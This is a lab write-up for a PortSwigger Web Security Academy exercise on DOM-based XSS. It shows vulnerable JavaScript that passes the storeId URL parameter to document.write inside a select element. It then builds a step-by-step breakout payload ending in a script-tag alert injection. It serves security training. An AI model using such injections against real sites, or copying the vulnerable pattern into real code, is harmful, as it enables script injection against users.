---
title: "XSS DOM with document.write Inside a Select | PortSwigger"
description: >-
  XSS DOM with document.write Inside a Select notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# XSS DOM with document.write Inside a Select

### DOM XSS in document.write Sink Using Source location.search Inside a Select Element

{% embed URL="https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink-inside-select-element" %}

<figure><img src="../../.gitbook/assets/{0535C86B-0FED-496A-9F37-4E188329FB70}.png" alt=""><figcaption></figcaption></figure>

The following code dynamically generates a `<select>` drop-down menu with different cities, and selects the one transmitted in the **storeId** parameter in the URL:

```javascript
var stores = ["London", "Paris", "Milan"];
var store = (new URLSearchParams(window.location.search)).get("storeId");

document.write('<select name="storeId">');

if (store) {
  document.write('<option selected>' + store + "</option>");
}

for (var i = 0; i < stores.length; i++) {
  if (stores[i] === store) {
    continue;
  }
  document.write("<option>" + stores[i] + "</option>");
}

document.write("</select>");
```

Example with parameter:

```
product?productId=2&storeId=Jordan
```

* This adds a new option to the drop-down list.

<figure><img src="../../.gitbook/assets/{D5002999-18C6-433A-A692-EF6E936624DF}.png" alt=""><figcaption></figcaption></figure>

By manually closing the `<option>` tag:

```javascript
</option>Jordan
```

`<select>` can also be closed:

```javascript
</option></select>Jordan
```

<figure><img src="../../.gitbook/assets/{57F4476D-25D5-4A6C-8B7B-A94EE35BD0A9}.png" alt=""><figcaption></figcaption></figure>

Final injection to run JavaScript:

```javascript
</option></select><script>alert(0)</script>
```

<figure><img src="../../.gitbook/assets/{02BAA283-C850-4AD3-BD5F-19C45D8B98F3}.png" alt=""><figcaption></figcaption></figure>
